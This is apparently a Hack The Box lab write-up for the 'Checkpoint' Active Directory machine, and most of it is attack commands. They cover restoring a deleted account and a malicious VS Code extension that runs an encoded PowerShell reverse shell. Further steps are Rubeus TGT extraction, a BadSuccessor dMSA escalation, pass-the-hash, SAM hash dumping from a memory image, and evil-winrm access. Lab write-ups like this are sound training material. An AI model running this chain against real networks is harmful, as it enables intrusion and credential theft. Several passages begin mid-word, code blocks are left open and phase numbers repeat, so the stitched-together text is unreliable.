# Hack The Box — Checkpoint

## Overview

| Field | Details |
|---|---|
| Machine | Checkpoint |
| Platform | Hack The Box |
| Operating System | Windows Server 2025 |
| Difficulty | Medium |
| IP Address | `$TARGET_IP` |
| User | alex.turner / mark.davies / ryan.brooks / svc_deploy |
| Privilege Escalation | BadSuccessor (dMSA) |
| Final Status | User + Root (reference writeup) |

`$TARGET_IP` represents the current IP address assigned to the machine.


Phase 1: Reconnaissance & Environment Setup

# 1. Port Scanning with Nmap

The initial Nmap scan identifies Active Directory services, including Kerberos, LDAP, and SMB. It also reports a significant clock skew relative to the target.

**Command:**

```bash
nmap -sC -sV -T4 -p- $TARGET_IP
```

# 1. Time Synchronization and Host Configuration

Kerberos authentication requires our local system clock to be within five minutes of the Domain Controller’s clock. We synchronize our time and configure local hostname resolution using `$TARGET_IP`.

## Time Synchronization

```bash
sudo ntpdate $TARGET_IP
```

## Host Configuration

```bash
echo "$TARGET_IP dc01 dc01.checkpoint.htb checkpoint.htb" | sudo tee -a /etc/hosts
```

# 2. Initial Enumeration (`alex.turner`)

Using the initial credentials (`alex.turner` / `Checkpoint2024!`), we enumerate network shares and Active Directory user accounts using NetExec.

## Network Share Enumeration

```bash
netexec smb $TARGET_IP -u 'alex.turner' -p 'Checkpoint2024!' --shares
```

**Result:** The enumeration identifies the `DevDrop` share, a VS Code extension repository, and the restricted `VMBackups` share.

## Domain User Enumeration

```bash
netexec ldap $TARGET_IP -u 'alex.turner' -p 'Checkpoint2024!' --users
```

**Result:** The enumeration identifies `svc_deploy` as a service account of interest.
k's account was deleted and resides in the Active Directory `Deleted Objects` container.

## 🔵 PHASE 2 — LATERAL MOVEMENT

## 🔍 3. BloodHound & Deleted Objects

We collect BloodHound data using `bloodyAD` to analyze Active Directory permissions and deleted objects.

### 💻 COMMAND

```bash
bloodyAD -d checkpoint.htb --host dc01.checkpoint.htb -u alex.turner -p 'Checkpoint2024!' get bloodhound





# 🔷 4. RESTORING THE ACCOUNT

We use `bloodyAD` to restore the tombstoned account back to the `Employees` Organizational Unit (OU).

## 💻 COMMAND

```bash
bloodyAD -d checkpoint.htb --host dc01.checkpoint.htb -u alex.turner -p 'Checkpoint2024!' \
  set restore 'CN=Mark Davies\OADEL:2217e877-e2a2-4707-91d4-99ede36f367e,CN=Deleted Objects,DC=checkpoint,DC=htb'
```



<p align="center">
  <img src="https://img.shields.io/badge/PHASE%202-LATERAL%20MOVEMENT-0969DA?style=for-the-badge">
</p>

# 🔷 5. PASSWORD REUSE VERIFICATION

We perform a password reuse verification to confirm whether `mark.davies` uses the same password as the initial account.

## 💻 COMMAND

```bash
netexec smb $TARGET_IP -u 'Mark.Davies' -p 'Checkpoint2024!'
```


<p align="center">
  <img src="https://img.shields.io/badge/PHASE%203-SUPPLY%20CHAIN%20ATTACK-0969DA?style=for-the-badge&labelColor=161B22">
</p>

# 🔴 PHASE 3: SUPPLY CHAIN ATTACK (INITIAL SHELL)

The `DevDrop` share description indicates that it automatically processes `.vsix` packages compatible with VS Code engine version `1.118.0`. We craft a malicious extension to gain code execution.

---

# 6. CRAFTING THE MALICIOUS .VSIX

We create a directory structure containing `package.json`, `extension.js`, and `[Content_Types].xml`.

## 📄 EXTENSION.JS PAYLOAD

```javascript
const cp = require('child_process');
exports.activate = function() {
    cp.exec('powershell -e <BASE64_ENCODED_REVERSE_SHELL>');
}
exports.deactivate = function() {}
```

We package it into a ZIP file renamed as `.vsix`.

## 💻 PACKAGING COMMAND

```bash
zip -r ../evil.vsix [Content_Types].xml extension/
```

# 🔵 7. UPLOAD & EXECUTION

We upload the crafted VS Code extension to the `DevDrop` share using `smbclient` while a Netcat listener waits for an incoming connection.

## 💻 COMMAND 1 — UPLOAD EXTENSION

```bash
smbclient //$TARGET_IP/DevDrop -U 'checkpoint.htb/Mark.Davies%Checkpoint2024!' -c 'put evil.vsix'
```

## 💻 COMMAND 2 — NETCAT LISTENER

```bash
nc -lvnp 4444
```

ooks`.

# 🔴 PHASE 4: PRIVILEGE ESCALATION

**BadSuccessor / CVE-2025-53779**

BloodHound reveals that `ryan.brooks` has `GenericWrite` permissions over the `SVC_DEPLOY` service account.

We investigate Windows Server 2025's delegated Managed Service Account (dMSA) functionality and the BadSuccessor privilege-escalation technique.

---

# 8. TGT EXTRACTION (tgtdeleg)

We upload `Rubeus.exe` to the target and extract Ryan's Kerberos Ticket Granting Ticket (TGT) directly from memory through GSS-API, bypassing the need for his plaintext password.

### 💻 COMMAND 1 — RUBEUS (TARGET)

```powershell
.\Rubeus.exe tgtdeleg /nowrap
```

We decode the Base64 output on our Kali machine and convert it into `.ccache` format using Impacket.

### 💻 COMMAND 2 — DECODE KERBEROS TICKET

```bash
cat ryan.b64_kirbi | base64 -d > ryan.kirbi
```

### 💻 COMMAND 3 — TICKET CONVERSION

```bash
impacket-ticketConverter ryan.kirbi ryan.ccache
```

### 💻 COMMAND 4 — SET KERBEROS CACHE

```bash
export KRB5CCNAME=ryan.ccache
```
# 🔴 9. EXPLOITING BADSUCCESSOR

We use `bloodyAD` to create a malicious Delegated Managed Service Account (dMSA), named `evil-dmsa$`, and configure it as the successor to `SVC_DEPLOY`.

The KDC exposes the previous RC4 hash associated with `SVC_DEPLOY` in the Kerberos ticket response.

## 💻 COMMAND — BADSUCCESSOR

```bash
bloodyAD \
  --host dc01.checkpoint.htb \
  -d checkpoint.htb \
  -u ryan.brooks \
  -k add badSuccessor evil-dmsa$ \
  -t 'CN=SVC_DEPLOY,OU=SERVICEACCOUNTS,DC=CHECKPOINT,DC=HTB' \
  --ou 'OU=DMSAHolder,DC=checkpoint,DC=htb'
```

## 🔍 RESULT — CREDENTIAL EXTRACTION

**Target Account:** `svc_deploy`

**Credential Type:** RC4 Hash

# 🟣 PHASE 5: MEMORY FORENSICS & ROOT COMPROMISE

---

# 10. EXTRACTING THE MEMORY SNAPSHOT

We use Pass-the-Hash with the recovered `svc_deploy` credentials to access the restricted `VMBackups` share and download a 2 GB raw RAM dump.

### 💻 COMMAND — DOWNLOAD MEMORY SNAPSHOT

```bash
smbclient "//$TARGET_IP/VMBackups" \
  -U 'checkpoint.htb/svc_deploy%e16081eb077aca74bdbf8af12af43ac9' \
  --pw-nt-hash \
  -c 'cd "NightlyBackup_2024-11-01/memory forensics"; get "Windows Server 2019-Snapshot1.vmem"'
```

### 📁 DOWNLOADED FILE

`Windows Server 2019-Snapshot1.vmem`

---

# 11. VOLATILITY 3 ANALYSIS

We use the Volatility 3 memory forensics framework to analyze the captured RAM image and extract password hashes from the Windows SAM database.

### 💻 COMMAND — HASH DUMP

```bash
vol -q -f "Windows Server 2019-Snapshot1.vmem" windows.hashdump.Hashdump

etion of the Checkpoint lab.





# 🏁 12. FINAL ACCESS (EVIL-WINRM)

We authenticate directly to the Domain Controller through WinRM using the recovered Administrator NTLM hash to obtain final privileged access.

## 💻 COMMAND — FINAL ACCESS

```text
[evil-winrm-py -i 10.129.212.6 -u administrator -H <Insert Hash>]
```

**Target:** `$TARGET_IP`

**Username:** `administrator`

**Authentication:** NTLM Hash

## 📄 READING THE ROOT FLAG

After establishing the WinRM session, we access the Administrator desktop and retrieve the `root.txt` file.

## ✅ RESULT

Successfully obtain Administrator-level access to the Domain Controller and retrieve the root flag.

---

# 📊 SUMMARY: COMPLETE ATTACK CHAIN

| #  | Phase                     | Tool              |
| -- | ------------------------- | ----------------- |
| 1  | Reconnaissance            | Nmap              |
| 2  | Enumeration               | NetExec           |
| 3  | Active Directory Analysis | BloodHound        |
| 4  | Account Restoration       | bloodyAD          |
| 5  | Supply Chain Attack       | VSIX              |
| 6  | Initial Shell             | Netcat            |
| 7  | Privilege Escalation      | BadSuccessor      |
| 8  | Kerberos Analysis         | Rubeus / Impacket |
| 9  | Memory Forensics          | Volatility 3      |
| 10 | Final Access              | Evil-WinRM        |

**Final Outcome:** Successful completion of the Checkpoint lab.



